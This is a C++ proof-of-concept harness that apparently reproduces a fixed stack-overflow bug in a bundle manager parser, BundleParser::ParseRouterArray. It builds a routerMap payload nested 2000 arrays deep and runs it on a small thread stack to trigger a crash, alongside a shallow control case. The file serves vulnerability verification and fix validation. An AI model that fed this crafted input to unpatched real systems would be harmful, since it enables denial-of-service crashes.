/* Equivalent ASan harness for the routerMap JSON deep-copy stack overflow
 * (CWE-674 unbounded recursion -> stack exhaustion in BundleParser::ParseRouterArray).
 *
 * Case: bundle_router_map_deep_copy_stack_overflow
 * Defect: foundation/bundlemanager/bundle_framework/services/bundlemgr/src/bundle_parser.cpp
 *   (本地 2026-12-10 快照，修复前)
 *   - L671: `nlohmann::json routerJson = jsonBuf.at(ROUTER_MAP);` deep-copies the whole
 *     routerMap subtree by value. nlohmann::json copy/destruction recurse per nesting
 *     level, so a hostile routerMap profile with thousands of nested arrays overflows
 *     the 128KB worker stack before the is_array()/object checks run.
 *   - L687-689: customData is dump()'ed before its size is checked (separate upstream fix;
 *     not exercised here).
 *
 * Upstream fix 87847710 / MR !12628 (2026-12-14): bind `const nlohmann::json &routerJson`
 * instead of copying, and validate customData depth/size iteratively before dump().
 *
 *   ./repro control   shallow routerMap -> ERR_OK, 1 item, customData kept
 *   ./repro trigger   routerMap nested 2000 arrays on a 128KB thread stack -> stack overflow
 */
#include "shim.h"

#include <pthread.h>

#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

namespace OHOS {
namespace AppExecFwk {
#include "extracted.inc"
}  // namespace AppExecFwk
}  // namespace OHOS

using namespace OHOS::AppExecFwk;

static constexpr int TRIGGER_DEPTH = 2000;

struct WorkerArg {
    std::string payload;
    bool control = false;
    bool probe = false;
    ErrCode ret = -1;
    size_t count = 0;
    std::string custom;
};

static std::string makeDeepRouterMap(int depth)
{
    std::string json = "{\"routerMap\":";
    json.append(static_cast<size_t>(depth), '[');
    json += "1";
    json.append(static_cast<size_t>(depth), ']');
    json += "}";
    return json;
}

static void *worker(void *p)
{
    WorkerArg *arg = static_cast<WorkerArg *>(p);
    if (arg->probe) {
        /* Show the real nlohmann parser itself survives this depth on the same
         * 128KB stack; the crash comes from the by-value copy at L671. */
        fprintf(stderr, "[probe] nlohmann::json::parse on 128KB stack ... ");
        fflush(stderr);
        nlohmann::json probeJson = nlohmann::json::parse(arg->payload, nullptr, false, true);
        fprintf(stderr, "ok discarded=%d\n", probeJson.is_discarded() ? 1 : 0);
        fflush(stderr);
    }
    BundleParser parser;
    std::vector<RouterItem> routerArray;
    fprintf(stderr, "[run] %s BundleParser::ParseRouterArray(payload=%zu bytes)\n",
        arg->control ? "control" : "trigger", arg->payload.size());
    fflush(stderr);
    arg->ret = parser.ParseRouterArray(arg->payload, routerArray);
    arg->count = routerArray.size();
    if (!routerArray.empty()) {
        arg->custom = routerArray.front().customData;
    }
    fprintf(stderr, "[run] ParseRouterArray returned %d routerArray.size=%zu customData=%s\n",
        arg->ret, arg->count, arg->custom.empty() ? "<empty>" : arg->custom.c_str());
    fflush(stderr);
    return nullptr;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    WorkerArg arg;
    arg.control = control;
    if (control) {
        arg.payload = "{\"routerMap\":[{\"name\":\"route\",\"customData\":{\"k\":\"v\"}}]}";
    } else {
        arg.payload = makeDeepRouterMap(TRIGGER_DEPTH);
        arg.probe = true;
    }

    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 128 * 1024);
    pthread_t tid;
    int rc = pthread_create(&tid, &attr, worker, &arg);
    if (rc != 0) {
        fprintf(stderr, "[run] pthread_create failed rc=%d\n", rc);
        return 2;
    }
    pthread_join(tid, nullptr);

    if (control) {
        bool ok = (arg.ret == ERR_OK && arg.count == 1 && arg.custom == "{\"k\":\"v\"}");
        fprintf(stderr, "[run] control %s\n", ok ? "PASS" : "FAIL");
        return ok ? 0 : 1;
    }
    return 0;
}
